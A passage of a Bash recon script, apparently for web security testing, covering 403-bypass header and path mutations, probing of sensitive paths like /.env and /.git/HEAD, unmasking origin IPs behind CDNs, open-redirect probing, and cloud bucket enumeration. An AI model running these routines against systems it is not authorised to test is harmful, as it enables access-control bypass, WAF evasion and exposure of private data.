  upath=$(printf '%s' "$url" | sed -E 's|^[a-zA-Z]+://[^/]+||; s|[?#].*||')
  [[ -z "$upath" ]] && upath="/"
  slashpath="$upath"; [[ "$slashpath" != */ ]] && slashpath="${slashpath}/"

  local h v
  while IFS='|' read -r h v; do
    [[ -z "$h" ]] && continue
    v=${v//@SLASH@/$slashpath}
    v=${v//@PATH@/$upath}
    b403_try "HDR $h: $v" "$url" -H "$h: $v"
  done << 'HDRS'
X-Original-URL|@PATH@
X-Rewrite-URL|@PATH@
X-Original-URL|@SLASH@
X-Rewrite-URL|@SLASH@
X-Forwarded-For|127.0.0.1
X-Custom-IP-Authorization|127.0.0.1
X-Originating-IP|127.0.0.1
X-Remote-IP|127.0.0.1
X-Client-IP|127.0.0.1
X-Forwarded-Host|localhost
X-Host|localhost
Forwarded|for=127.0.0.1;host=localhost
X-HTTP-Method-Override|GET
X-Method-Override|GET
HDRS

  # --- path normalisation --------------------------------------------------
  # --path-as-is matters: curl squashes `/..` and `//` client-side by default,
  # so the server would never see the disagreement this test exists to probe.
  local p
  for p in "/." "/?" "/;" ";/" "%20" "/.." "..;/" "%2e%2e/" "/./"; do
    b403_try "PATH +$p" "${url}${p}" --path-as-is
  done

  rm -rf "$tmp"
  return 0
}

# ============================================================================
#  PHASE 15 — ACCESS-CONTROL BYPASS (401/403)
# ============================================================================
# A 403 is not "nothing there". It is a server confirming a resource exists
# and refusing *you* — and frontends, proxies, WAFs and backends routinely
# disagree about what that refusal means. That disagreement is the bug.
#
# Two sources, deliberately — and only one of them is trusted:
#   1. body-verified curl tier — always runs. Every mutation is replayed with
#      its response body and judged against two controls from the same host
#      (the refusal body, and the site's front page). Only a 2xx whose bytes
#      match neither control is a VERIFIED bypass; each rejection keeps its
#      own line and reason.
#   2. nomore403 — extra coverage when installed. Its payload column is a
#      human description that this script cannot re-issue faithfully, so its
#      findings are recorded as NEEDS-VERIFICATION in a separate file instead
#      of being counted as bypasses.
#
# The distinction matters: the Nov-4 run recorded status changes as findings
# and produced several that were an advertised 204, a normalised front page,
# or a redirect to a login page.
phase_bypass403() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 15: ACCESS-CONTROL BYPASS ══════════${NC}"
  local LIVE="$OUTDIR/live/urls.txt"
  local BLOCKED="$OUTDIR/vulns/blocked_urls.txt"
  local FINDINGS="$OUTDIR/vulns/bypass_403.txt"

  # --- 1. Find URLs that are actually refusing us -------------------------
  # The probe phase already recorded a status code per host, so this costs
  # nothing: grep the codes we care about instead of re-requesting.
  : > "$BLOCKED"
  if [[ -s "$LIVE" ]]; then
    grep -E '\[(401|403|405|407|451)\]' "$LIVE" 2>/dev/null \
      | awk '{print $1}' | sort -u > "$BLOCKED"
  fi

  # Root URLs rarely contain the interesting blocked paths, so probe a small
  # set of commonly-restricted locations on a bounded number of hosts.
  local SENSITIVE_PATHS=(
    /admin /admin/ /administrator /login /wp-admin /wp-login.php
    /backup /backup.zip /.git/HEAD /.env /api/v1 /server-status /phpmyadmin
    /.well-known/security.txt /config.json
  )
  local HOSTS="$OUTDIR/scan/probe_hosts.txt"
  if [[ -s "$LIVE" ]]; then
    awk '{print $1}' "$LIVE" | head -25 | sed -E 's|https?://||; s|/.*||' \
      | sort -u > "$HOSTS"
    if [[ -s "$HOSTS" ]]; then
      log "Probing $(count_lines "$HOSTS") hosts x ${#SENSITIVE_PATHS[@]} restricted paths..."
      local par=$(( THREADS * 2 )); (( par > 40 )) && par=40
      # printf each path once, then fan out over hosts with xargs.
      printf '%s\n' "${SENSITIVE_PATHS[@]}" > "$OUTDIR/scan/paths.txt"
      xargs -a "$HOSTS" -P "$par" -I{} bash -c '
        h="$1"; paths="$2"; out="$3"
        while IFS= read -r p; do
          for s in https http; do
            c=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 6 \
                  -H "User-Agent: Mozilla/5.0" "$s://$h$p" 2>/dev/null)
            case "$c" in 401|403|405|407|451)
              echo "$s://$h$p" >> "$out"; break;;
            esac
          done
        done < "$paths"
      ' _ {} "$OUTDIR/scan/paths.txt" "$BLOCKED" 2>/dev/null
      sort -u "$BLOCKED" -o "$BLOCKED"
    fi
  fi

  local bc=$(count_lines "$BLOCKED")
  if (( bc == 0 )); then
    info "No 401/403/405 responses found — nothing to bypass"
    phase_done "bypass403"
    return 0
  fi
  warn "$bc URL(s) returning access-controlled responses"
  head -10 "$BLOCKED"

  : > "$FINDINGS"
  local REJ="$OUTDIR/vulns/bypass_403.rejected.txt"
  local UNV="$OUTDIR/vulns/bypass_403.unverified.txt"
  local VERD="$OUTDIR/scan/bypass_verdicts.txt"
  : > "$REJ"; : > "$UNV"; : > "$VERD"

  # --- 2. Body-verification tier (always runs) ----------------------------
  # Bounded (~30 requests per blocked URL) and tool-independent, so the
  # trusted verdicts exist on every run rather than only when a helper happens
  # to be installed. Each mutation is judged against two controls from the
  # same host, and each rejection is written down with its reason.
  log "Body-verifying mutations on $bc blocked URL(s)..."
  export -f bypass403_one b403_try
  local par=$(( THREADS * 2 )); (( par > 30 )) && par=30
  xargs -a "$BLOCKED" -P "$par" -I{} \
    bash -c 'bypass403_one "$1" "$2"' _ {} "$VERD" 2>/dev/null
  sort -u "$VERD" -o "$VERD" 2>/dev/null
  awk -F'\t' '$2 == "VERIFIED"' "$VERD" > "$FINDINGS"
  awk -F'\t' '$2 != "VERIFIED"' "$VERD" > "$REJ"

  # --- 3. nomore403: extra coverage, replayed where possible --------------
  if [[ -n "${TOOLS[nomore403]:-}" ]]; then
    local pf="" fflag=""
    pf=$(find_nomore403_payloads || true)
    [[ -n "$pf" ]] && fflag="-f '$pf'"
    [[ -z "$pf" ]] && warn "nomore403 payloads not found — only unicode/http-versions will run"
    log "Running nomore403 on $bc target(s) for extra coverage..."
    local RAW403="$OUTDIR/scan/nomore403_raw.txt"
    # stdin MUST be detached here. nomore403 reads stdin whenever it is not a
    # TTY, and this script is normally launched as `printf 'y\n' | recon.sh …`
    # to answer its own "Continue anyway?" prompt. Once that prompt has been
    # answered the pipe sits at EOF, so nomore403 consumes an empty target list
    # INSTEAD of the -u file, prints nothing and exits 0 — the phase then saw a
    # 0-byte raw file on every run and fell through to the curl tier every time.
    # (With a not-yet-drained pipe it is worse: it parses the literal `y` as a
    # URL and dies with `invalid URI scheme "" … : y`.) `< /dev/null` makes the
    # behaviour identical to an interactive terminal.
    run_cmd "nomore403" bash -c "timeout 900 '${TOOLS[nomore403]}' -u '$BLOCKED' --no-banner $fflag --unique < /dev/null > '$RAW403' 2>&1"

    # nomore403's human output is decoration-heavy, and its result lines START
    # WITH THE STATUS CODE, not the URL:
    #
    #   ━━━━━━━━━━━━ DEFAULT REQUEST ━━━━━━━━━━━━━
    #   403      9 bytes http://127.0.0.1/admin
    #   ━━━━━━━━━━━━━━━ HEADERS ━━━━━━━━━━━━━━━━━
    #   200     26 bytes X-Original-URL: *
    #
    # The first version of this phase used `grep -E '^(https?://|...)'`, which
    # matches NEITHER shape — so it deleted every finding, reported "no
    # findings", and quietly forced the curl fallback tier on every single run.
    # Parse it instead:
    #   * `cur` is taken only from the line that follows DEFAULT REQUEST, so a
    #     payload that itself contains a URL (…/admin/%00) cannot steal it
    #   * any later 2xx line is a mutation that changed a 4xx baseline
    #
    # The payload column is a human description ("HTTP/1.0", a unicode escape,
    # "X-Original-URL: *") and cannot be re-issued faithfully, so these rows
    # are kept as NEEDS-VERIFICATION in their own file instead of being
    # promoted to VERIFIED — a status line from another tool is still only a
    # status line.
    if [[ -s "$RAW403" ]]; then
      awk '
        /DEFAULT REQUEST/            { want = 1; next }
        want && /https?:\/\//        {
          for (i = 1; i <= NF; i++)
            if ($i ~ /^https?:\/\//) { cur = $i; break }
          want = 0
        }
        cur != "" && $1 ~ /^2[0-9][0-9]$/ {
          payload = $4
          for (i = 5; i <= NF; i++) payload = payload " " $i
          printf "%s\tNEEDS-VERIFICATION\tnomore403: %s, %s bytes, payload \"%s\" (not replayed)\n",
                 cur, $1, $2, payload
        }
      ' "$RAW403" >> "$UNV" 2>/dev/null
      sort -u "$UNV" -o "$UNV" 2>/dev/null
      local nc=$(count_lines "$UNV")
      (( nc > 0 )) && warn "  nomore403 reported $nc finding(s) that could not be replayed → vulns/bypass_403.unverified.txt"
    fi
  else
    log "nomore403 not installed — curl mutation tier above is the only source"
    warn "  install: go install github.com/devploit/nomore403@latest"
    warn "  payloads: git clone --depth 1 https://github.com/devploit/nomore403 ~/nomore403"
  fi

  local fc=$(count_lines "$FINDINGS")
  local rc=$(count_lines "$REJ")
  local uc=$(count_lines "$UNV")
  if (( fc > 0 )); then
    err "VERIFIED access-control bypasses: $fc"
    echo ""
    head -30 "$FINDINGS"
  fi
  (( rc > 0 )) && info "  rejected candidates: $rc → vulns/bypass_403.rejected.txt (reason on each line)"
  (( uc > 0 )) && warn "  unverified (nomore403): $uc → vulns/bypass_403.unverified.txt"
  if (( fc == 0 )); then
    if (( rc > 0 )); then
      info "$rc mutation(s) returned 2xx but failed the body checks — none is a bypass"
    else
      info "No bypass found for the $bc blocked URL(s) — these held"
    fi
  fi

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "bypass403"
}

# ---------------------------------------------------------------------------
# Origin-IP helpers
# ---------------------------------------------------------------------------
# origin_cdn_sig <ip> <host> [scheme]
# Echoes a THREE-WAY verdict, because two of the three outcomes look identical
# to a naive `grep -c`:
#
#   CDN      — edge headers present; hitting this IP bypasses nothing
#   DIRECT   — got a real response with no edge headers; a genuine direct path
#   UNKNOWN  — no response at all; cannot say, so must NOT be claimed
#
# Why this has to be three-way: `curl -skI https://<cloudflare-ip>/` returns
# NOTHING, not a clean 200. TLS SNI carries the IP address, Cloudflare has no
# zone for it, and the connection yields zero bytes. Reading that empty string
# as "no CDN headers" is exactly what labelled two Cloudflare IPs as ORIGIN on
# the first live run. Plain HTTP has no SNI problem and does answer
# (`Server: cloudflare`, `CF-RAY`), so a failed HTTPS probe falls back to it.
origin_cdn_sig() {
  local ip="$1" host="$2" want="${3:-https}"
  local s out hdrs any=0

  for s in "$want" https http; do
    out=$(curl -skI --max-time 8 -H "Host: $host" "$s://$ip/" 2>/dev/null)
    [[ -z "$out" ]] && continue          # silent failure = inconclusive, not "clean"
    any=1
    hdrs=$(grep -icE '^(cf-ray|x-amz-cf-id|x-fastly-request-id|x-sucuri-id|x-akamai-|x-cache:|server: cloudflare|server: cloudfront|server: akamai|server: fastly|via: .*varnish)' <<<"$out")
    (( hdrs > 0 )) && { echo "CDN"; return 0; }
  done

  (( any == 1 )) && { echo "DIRECT"; return 0; }
  echo "UNKNOWN"
  return 0
}

# ============================================================================
#  PHASE 16 — ORIGIN IP UNMASKING (behind CDN / WAF)
# ============================================================================
# Everything gathered so far talks to the edge. The edge applies WAF rules the
# origin may not, and rate limits the origin may not — so a host that blocks
# you through Cloudflare may answer happily when addressed directly.
#
# The IP is only interesting if it is NOT an edge PoP; origin_cdn_sig()
# performs that filter so a Cloudflare IP is never reported as an origin.
phase_origin_ip() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 16: ORIGIN IP UNMASKING ══════════${NC}"
  local SD="$OUTDIR/subdomains"
  local CHOSTS="$OUTDIR/scan/origin_candidate_hosts.txt"
  local CIPS="$OUTDIR/scan/origin_candidate_ips.txt"
  local MATCH="$OUTDIR/vulns/origin_matches.txt"

  # --- 1. Baseline: what does the target look like through its proxy? -----
  local bl_code bl_len
  bl_code=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 10 "https://$TARGET/" 2>/dev/null)
  bl_len=$(curl -sk -o /dev/null -w "%{size_download}" --max-time 10 "https://$TARGET/" 2>/dev/null)

  local proxied=0 cdn_sig=""
  cdn_sig=$(curl -skI --max-time 10 "https://$TARGET/" 2>/dev/null \
              | tr -d '\r' \
              | grep -iE '^(cf-ray|x-amz-cf-id|x-fastly-request-id|x-sucuri-id|x-akamai-|server: cloudflare|server: cloudfront|server: akamai|server: fastly)' \
              | head -1)
  [[ -n "$cdn_sig" ]] && proxied=1

  # The posture gets its own file instead of living only in a console line
  # nobody re-reads, and it has THREE states rather than two:
  #
  #   DIRECT   not behind Cloudflare or any other third-party platform. This
  #            is the good case — no edge to bypass, DNS already holds the
  #            real servers — and it is recorded as a positive finding rather
  #            than left as an empty table that reads like nothing was checked.
  #   PROXIED  an edge was found, so the origin behind it is worth hunting.
  #   UNKNOWN  the baseline request itself failed. Split out on purpose: a
  #            dead probe returns no headers at all, and "no CDN headers"
  #            from an unreachable target would otherwise be filed as the
  #            good DIRECT case while the truth is that we never got an
  #            answer — the exact false negative the network-error ledger
  #            exists to prevent.
  local POSTURE="$OUTDIR/scan/origin_posture.txt"
  if [[ "$bl_code" == "000" || -z "$bl_code" ]]; then
    printf 'UNKNOWN\t%s\tbaseline request failed (HTTP %s) — posture not determined\n' "$TARGET" "${bl_code:-000}" > "$POSTURE"
    warn "Posture: UNKNOWN — could not reach $TARGET, its headers were never read"
    warn "         not claiming 'no proxy': absence of evidence from a dead probe"
  elif (( proxied == 0 )); then
    printf 'DIRECT\t%s\tno CDN/WAF signature — not behind Cloudflare or any other third-party platform\n' "$TARGET" > "$POSTURE"
    info "Posture: DIRECT — $TARGET is not behind Cloudflare or any third-party platform"
    info "         good: no edge to bypass, DNS already holds the real servers"
    info "         candidate IPs below are confirmed serving, not unmasked"
  else
    printf 'PROXIED\t%s\tCDN/WAF edge detected (%s)\n' "$TARGET" "$cdn_sig" > "$POSTURE"
    warn "Posture: PROXIED — CDN/WAF edge detected, looking for the origin behind it"
    info "         edge evidence: $cdn_sig"
  fi
  info "Baseline: HTTP $bl_code, $bl_len bytes"

  # Bucket paths are declared and CREATED here rather than at the point of
  # use: this phase returns early from three places below, and a file that is
  # missing is a different signal from one that is empty to anything reading
  # these results later.
  local C_ORIG="$OUTDIR/vulns/origin_confirmed.txt"
  local C_EDGE="$OUTDIR/vulns/origin_edge.txt"
  local C_INCO="$OUTDIR/vulns/origin_inconclusive.txt"
  local C_DIRT="$OUTDIR/vulns/origin_direct.txt"
  : > "$C_ORIG"; : > "$C_EDGE"; : > "$C_INCO"; : > "$C_DIRT"

  # --- 2. Candidate IPs ---------------------------------------------------
  # Sources that routinely resolve to infrastructure *behind* the edge:
  # names that are rarely proxied, MX targets, then a bounded sweep of the
  # general resolved set. Kept bounded because resolved.txt can hold tens of
  # thousands of names and dig is one-lookup-per-name.
  : > "$CHOSTS"
  {
    grep -iE '^(mail|smtp|mx|mx[0-9]+|ftp|vpn|cpanel|webmail|autodiscover|direct|origin|src|ns[0-9]+)\.' \
      "$SD/resolved.txt" 2>/dev/null
    dig +short MX "$TARGET" 2>/dev/null | awk '{print $2}' | sed 's/\.$//'
    head -100 "$SD/resolved.txt" 2>/dev/null
  } | sed 's/\.$//' | grep -v '^$' | sort -u > "$CHOSTS"

  if [[ ! -s "$CHOSTS" ]]; then
    warn "No candidate hosts to resolve — Phase 1 produced nothing"
    phase_done "origin_ip"
    return 0
  fi

  log "Resolving $(count_lines "$CHOSTS") candidate host(s)..."
  local par=$(( THREADS * 4 )); (( par > 80 )) && par=80
  xargs -a "$CHOSTS" -P "$par" -I{} \
    bash -c 'dig +short +time=2 +tries=1 "$1" A 2>/dev/null | grep -E "^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$"' _ {} \
    2>/dev/null | sort -u > "$CIPS"

  local ic=$(count_lines "$CIPS")
  if (( ic == 0 )); then
    warn "No candidate IPs resolved"
    phase_done "origin_ip"
    return 0
  fi
  info "Candidate IPs: $ic"
  : > "$MATCH"

  # --- 2b. CF-Hero + CloakQuest3r: enrich the candidate set ---------------
  # Almost every target today sits behind Cloudflare, so the edge is the norm
  # rather than the exception — these two run BEFORE the similarity matcher so
  # their IPs join the same $CIPS pool and get the same CDN-vs-origin verdict.
  #
  # Two hard-won details:
  #   * cf-hero REJECTS bare domains ("does not start with http or https.
  #     Skipping…") — input must be scheme-qualified URLs.
  #   * CloakQuest3r calls input() on the Cloudflare path (custom-wordlist
  #     question). With stdin at EOF it dies with EOFError; with the script's
  #     usual `printf 'y\n' |` prompt-answer pipe it would consume that. Feed it
  #     an explicit `no` and run it from $OUTDIR — it downloads wordlist.txt
  #     into the CURRENT directory, which is exactly the stray-file trap that
  #     produced the 7MB `-` earlier.
  local CQ
  CQ=$(find_cloakquest3r || true)

  if [[ -n "${TOOLS[cf-hero]:-}" ]]; then
    local cf_in="$OUTDIR/scan/cfhero_urls.txt" cf_raw="$OUTDIR/scan/cfhero_raw.txt"
    # Scheme-qualify, de-duping any scheme already present.
    sed -E 's|^[a-z]+://||; s|^|https://|' "$CHOSTS" 2>/dev/null | head -200 > "$cf_in"
    if [[ -s "$cf_in" ]]; then
      log "Running cf-hero (multi-source origin intelligence)..."
      run_cmd "cf-hero" bash -c \
        "timeout 600 '${TOOLS[cf-hero]}' -f '$cf_in' -w $(( THREADS > 16 ? 16 : THREADS )) < /dev/null > '$cf_raw' 2>&1"
      # Every IP it prints is a lead. Edge IPs are harmless here: they are
      # re-tested below and land in the EDGE bucket, not the ORIGIN bucket.
      grep -oE '\b([0-9]{1,3}\.){3}[0-9]{1,3}\b' "$cf_raw" 2>/dev/null | sort -u >> "$CIPS"
      grep -E 'real IP\(s\) found|behind Cloudflare' "$cf_raw" 2>/dev/null | tail -3
    fi
  else
    info "cf-hero not installed — skipping multi-source origin lookup"
  fi

  if [[ -n "$CQ" ]]; then
    local cq_raw="$OUTDIR/scan/cloakquest3r_raw.txt"
    log "Running CloakQuest3r (SSL/subdomain origin analysis)..."
    # `no` answers the custom-wordlist prompt; </dev/null guards every other
    # input() so a future prompt can never hang the whole run.
    ( cd "$OUTDIR/scan" && printf 'no\n' | timeout 900 python3 "$CQ" "$TARGET" \
        > "$cq_raw" 2>&1 ) || true
    if [[ -s "$cq_raw" ]]; then
      # Lines like: [+] Real IP Address of www.example.com: 104.20.23.154
      grep -iE 'real ip|visible ip|origin' "$cq_raw" | tail -5
      grep -oE '\b([0-9]{1,3}\.){3}[0-9]{1,3}\b' "$cq_raw" | sort -u >> "$CIPS"
    fi
  else
    info "CloakQuest3r not found — install: git clone https://github.com/spyboy-productions/CloakQuest3r ~/Tools/CloakQuest3r"
  fi

  # Re-dedupe and recount after the enrichment above.
  sort -u "$CIPS" -o "$CIPS"
  ic=$(count_lines "$CIPS")
  info "Candidate IPs after origin-intel enrichment: $ic"
  if (( ic == 0 )); then
    warn "No candidate IPs resolved"
    phase_done "origin_ip"
    return 0
  fi

  # --- 3. hakoriginfinder (Levenshtein body-similarity match) ------------
  if [[ -n "${TOOLS[hakoriginfinder]:-}" ]]; then
    log "Running hakoriginfinder (body-similarity match)..."
    local raw="$OUTDIR/scan/hakoriginfinder_raw.txt"
    # It reads IPs from stdin and takes the site via -h. Note -h here is the
    # *hostname* flag, not help — see the probe in TOOL_PROBE.
    run_cmd "hakoriginfinder" bash -c \
      "timeout 600 '${TOOLS[hakoriginfinder]}' -h 'https://$TARGET' -t $(( THREADS > 32 ? 32 : THREADS )) < '$CIPS' > '$raw' 2>&1"

    if [[ -s "$raw" ]]; then
      # Only MATCH lines are candidates, and each still has to prove it is not
      # an edge PoP before it is called an origin.
      grep '^MATCH' "$raw" 2>/dev/null | awk '{print $2}' | sort -u \
        | while IFS= read -r u; do
            [[ -z "$u" ]] && continue
            local ip=${u#*://} scheme=${u%%://*}
            ip=${ip%%:*}; ip=${ip%%/*}
            # Test on the same scheme hakoriginfinder actually matched on —
            # an http://:80 match must be verified over http, not https.
            case "$(origin_cdn_sig "$ip" "$TARGET" "$scheme")" in
              CDN)     printf '%s\tEDGE (CDN headers present — not an origin)\n' "$u" ;;
              DIRECT)  printf '%s\tORIGIN (matched target, answered with no CDN headers)\n' "$u" ;;
              *)       printf '%s\tINCONCLUSIVE (IP answered nothing — not claimed as origin)\n' "$u" ;;
            esac
          done >> "$MATCH"
    fi
  fi

  # --- 4. Fallback: direct comparison against the baseline ---------------
  if [[ ! -s "$MATCH" ]]; then
    if [[ -n "${TOOLS[hakoriginfinder]:-}" ]]; then
      log "hakoriginfinder found no matches — running direct-IP fallback"
    else
      log "hakoriginfinder not installed — running direct-IP fallback"
      warn "  install: go install github.com/hakluke/hakoriginfinder@latest"
    fi

    local ipf="$OUTDIR/scan/origin_check.sh"
    cat > "$ipf" << 'ORIGCHECK'
#!/usr/bin/env bash
ip="$1"; host="$2"; bl_len="$3"; out="$4"
# Probe BOTH schemes. HTTPS to a CDN IP often yields nothing at all (SNI is
# the IP, so the edge has no zone for it) — an empty reply must not be read
# as "no CDN headers", which is how a Cloudflare IP passed this filter once.
for scheme in https http; do
  r=$(curl -sk -o /dev/null -w "%{http_code} %{size_download}" \
        --max-time 8 -H "Host: $host" "$scheme://$ip/" 2>/dev/null)
  code=${r%% *}; len=${r##* }
  [[ "$code" =~ ^[23][0-9][0-9]$ ]] || continue

  hdrs=$(curl -skI --max-time 8 -H "Host: $host" "$scheme://$ip/" 2>/dev/null \
         | grep -icE '^(cf-ray|x-amz-cf-id|x-fastly-request-id|x-sucuri-id|x-akamai-|x-cache:|server: cloudflare|server: cloudfront|server: akamai|server: fastly|via: .*varnish)')
  if (( hdrs > 0 )); then
    printf '%s\tEDGE (CDN headers present — not an origin)\n' "$scheme://$ip/" >> "$out"
    exit 0
  fi
  # Body must be in the same ballpark as the baseline to be the same site.
  delta=$(( len - bl_len )); (( delta < 0 )) && delta=$(( -delta ))
  tol=$(( bl_len / 5 )); (( tol < 200 )) && tol=200
  (( delta > tol )) && exit 0
  printf '%s\tORIGIN (HTTP %s, %s bytes vs baseline %s, no CDN headers)\n' \
    "$scheme://$ip/" "$code" "$len" "$bl_len" >> "$out"
  exit 0
done
# Nothing answered on either scheme: record it as inconclusive rather than
# silently dropping it, so an empty result is never mistaken for "clean".
printf 'https://%s\tINCONCLUSIVE (no response — not claimed as origin)\n' "$ip" >> "$out"
exit 0
ORIGCHECK
    chmod +x "$ipf"
    xargs -a "$CIPS" -P "$par" -I{} \
      bash -c '"$1" "$2" "$3" "$4" "$5"' _ "$ipf" {} "$TARGET" "$bl_len" "$MATCH" 2>/dev/null
    sort -u "$MATCH" -o "$MATCH" 2>/dev/null
  fi

  # --- 4. Categorize the candidates ----------------------------------------
  # One mixed file forces the reader to eyeball every line to learn how many
  # were real. Split on the verdict so each bucket is countable and reviewable
  # on its own, and so "found nothing" and "found only edge PoPs" stop looking
  # identical. The files themselves were created next to $POSTURE above.
  if [[ -s "$MATCH" ]]; then
    awk -F'\t' -v CONF="$C_ORIG" -v EDGE="$C_EDGE" -v INCO="$C_INCO" '
      $2 ~ /^ORIGIN/        { print > CONF }
      $2 ~ /^EDGE/          { print > EDGE }
      $2 ~ /^INCONCLUSIVE/  { print > INCO }
    ' "$MATCH"
  fi

  # A DIRECT posture still deserves a positive record: which addresses
  # actually serve the target. Without it the good case writes no file at all
  # and "no origin findings" becomes indistinguishable from "nobody looked".
  local posture t_ip
  posture=$(head -n1 "$POSTURE" 2>/dev/null | cut -f1)
  if [[ "$posture" == "DIRECT" && -s "$OUTDIR/live/ips.txt" ]]; then
    while IFS= read -r t_ip; do
      [[ -n "$t_ip" ]] || continue
      printf '%s\tDIRECT (target not proxied — this address is the real server)\n' "$t_ip"
    done < "$OUTDIR/live/ips.txt" | sort -u > "$C_DIRT"
  fi

  local n_orig n_edge n_inco n_dirt
  n_orig=$(count_lines "$C_ORIG"); n_edge=$(count_lines "$C_EDGE")
  n_inco=$(count_lines "$C_INCO"); n_dirt=$(count_lines "$C_DIRT")

  local mc=$(count_lines "$MATCH")
  info "Origin candidates: $mc total → confirmed=$n_orig edge=$n_edge inconclusive=$n_inco direct=$n_dirt"
  if (( mc > 0 )); then
    warn "Origin/direct-IP findings: $mc"
    echo ""
    cat "$MATCH"
    warn "Verify each one manually: a MATCH is a body-similarity result, not proof."
  else
    info "No non-edge origin IP found"
    info "  (either the origin is not in DNS, or every candidate is an edge PoP)"
  fi

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "origin_ip"
}

# ============================================================================
#  PHASE 17 — OPEN REDIRECT / CRLF
# ============================================================================
# Oralyzer probes three redirect surfaces most scanners miss: the Location
# header, JavaScript-based redirects, and <meta http-equiv="refresh">. It also
# carries a CRLF/response-splitting mode, left off by default because that is
# a materially different (and louder) class of test than an open redirect.
phase_open_redirect() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 17: OPEN REDIRECT ══════════${NC}"

  if [[ -z "${TOOLS[oralyzer]:-}" ]]; then
    warn "oralyzer not installed — skipping"
    info "  install: pipx install oralyzer"
    phase_done "open_redirect"
    return 0
  fi

  local ALL="$OUTDIR/urls/all_urls.txt"
  local LIVE="$OUTDIR/live/urls.txt"
  local IN="$OUTDIR/scan/oralyzer_targets.txt"
  local JSON="$OUTDIR/vulns/open_redirect.json"

  # Redirect bugs live on parameterised endpoints — a bare path has nothing to
  # reflect. Rank query-string URLs first, then top up with plain live URLs so
  # a target that leaks redirects on path-only routes is still covered.
  {
    grep -E '\?.+=' "$ALL" 2>/dev/null | head -300
    grep -E '\?.+=' "$LIVE" 2>/dev/null | head -100
    head -100 "$LIVE" 2>/dev/null
  } | grep -E '^https?://' | sort -u | head -400 > "$IN"

  local tc
  tc=$(count_lines "$IN")
  if (( tc == 0 )); then
    info "No URLs to test — run an earlier phase first"
    phase_done "open_redirect"
    return 0
  fi

  log "Probing $tc URL(s) for open redirects..."
  # stdin detached: oralyzer takes its targets from -l, and this script is
  # normally launched through a `printf 'y\n' |` pipe that must not be drained
  # here (the same trap that silently disabled Phase 15's nomore403 tier).
  run_cmd "oralyzer" bash -c \
    "timeout 900 '${TOOLS[oralyzer]}' -l '$IN' -o '$JSON' \
       --workers $(( THREADS > 10 ? 10 : THREADS )) --timeout 10 \
       --quiet --no-color < /dev/null > '$OUTDIR/scan/oralyzer.log' 2>&1"

  if [[ -s "$JSON" ]]; then
    local rc
    rc=$(jq 'if type=="array" then length else (."results"//.findings//[])|length end' \
         "$JSON" 2>/dev/null || echo 0)
    warn "Open redirect findings: ${rc:-0}"
    jq -r '
      (if type=="array" then .[] else (.results//.findings//[])[] end)
      | [(.url//.target//"?"), (.payload//.payload_used//"?"), (.type//.filter//"?")]
      | @tsv' "$JSON" 2>/dev/null | head -30
  else
    info "No open redirect findings"
    head -5 "$OUTDIR/scan/oralyzer.log" 2>/dev/null
  fi

  phase_done "open_redirect"
}

# ============================================================================
#  PHASE 18 — CLOUD STORAGE ENUMERATION (S3 / Azure Blob / GCS)
# ============================================================================
# Two independent halves, because they catch different bugs:
#
#   PASSIVE — pull bucket names straight out of URLs we already collected.
#     If a bucket URL appears in a JS bundle or a page, someone referenced it
#     deliberately; whether it is readable is then one request away.
#   ACTIVE  — derive candidate names from the brand and probe each against
#     every provider. A wrong guess is one cheap DNS lookup, so the false
#     positive rate is low and a LISTABLE hit is a genuine finding.
#
# Classification is by response, not by exit code:
#   LISTABLE = 200 AND the body is a provider's listing document
#              (this is the reportable finding — public read)
#   EXISTS   = 401/403 — name is registered but private (informational)
#   ABSENT   = 404, or the hostname did not resolve at all
#
# bucket_probe <url> -> prints "<code>\t<verdict>"
bucket_probe() {
  local url="$1" raw code body
  raw=$(curl -skL --connect-timeout 3 --max-time 6 -w $'\n%{http_code}' "$url" 2>/dev/null)
  code=${raw##*$'\n'}
  body=${raw%$'\n'*}
  case "$code" in
    200)
      if grep -qiE 'ListBucketResult|<Contents>|EnumerationOfObjects|<Blob>|<BlockBlob>' <<<"$body"; then
        printf '200\tLISTABLE\n'
      else
        printf '200\tEXISTS\n'
      fi ;;
    401|403) printf '%s\tEXISTS\n' "$code" ;;
    404)     printf '404\tABSENT\n' ;;
    *)       printf '%s\tABSENT\n' "${code:-000}" ;;   # 000 = DNS/NXDOMAIN
  esac
}
export -f bucket_probe

phase_cloud_buckets() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 18: CLOUD STORAGE ENUMERATION ══════════${NC}"
  local OUT="$OUTDIR/scan/buckets"
  local FOUND="$OUTDIR/vulns/cloud_buckets.txt"
  mkdir -p "$OUT"
  : > "$FOUND"

  # ---- Pass 1: passive, from URLs already in hand --------------------------
  local BUCKETS="$OUT/passive_buckets.txt"
  : > "$BUCKETS"
  local ALL="$OUTDIR/urls/all_urls.txt"
  if [[ -s "$ALL" ]]; then
    # AWS bucket sits in the hostname; Azure likewise; GCS puts it in the path
    # OR in the hostname, so both shapes have to be matched.
    grep -oiE '[a-z0-9][a-z0-9._-]{1,62}\.s3([.-][a-z0-9-]+)?\.amazonaws\.com' "$ALL" 2>/dev/null \
      | sed -E 's/\.[^.]*$//; s/\.s3([.-].*)?$//' >> "$BUCKETS"
    grep -oiE '[a-z0-9][a-z0-9._-]{1,62}\.blob\.core\.windows\.net' "$ALL" 2>/dev/null \
      | sed 's/\.blob\.core\.windows\.net.*//' >> "$BUCKETS"
    grep -oiE 'storage\.googleapis\.com/[a-z0-9][a-z0-9._-]{1,62}' "$ALL" 2>/dev/null \
      | sed 's#.*/##' >> "$BUCKETS"
    grep -oiE '[a-z0-9][a-z0-9._-]{1,62}\.storage\.googleapis\.com' "$ALL" 2>/dev/null \
      | sed 's/\..*//' >> "$BUCKETS"
    sort -u "$BUCKETS" -o "$BUCKETS"
  fi
  info "Bucket names referenced by existing URLs: $(count_lines "$BUCKETS")"

  # ---- Pass 2: active, candidate names derived from the brand --------------
  local brand root
  brand="${TARGET%%.*}"                 # theelites.in -> theelites
  brand="${brand//[^a-zA-Z0-9-]/}"
  root="${TARGET//[^a-zA-Z0-9.-]/}"
  [[ -z "$brand" ]] && { warn "Could not derive a bucket brand from $TARGET"; phase_done "cloud_buckets"; return 0; }

  local suffixes=(
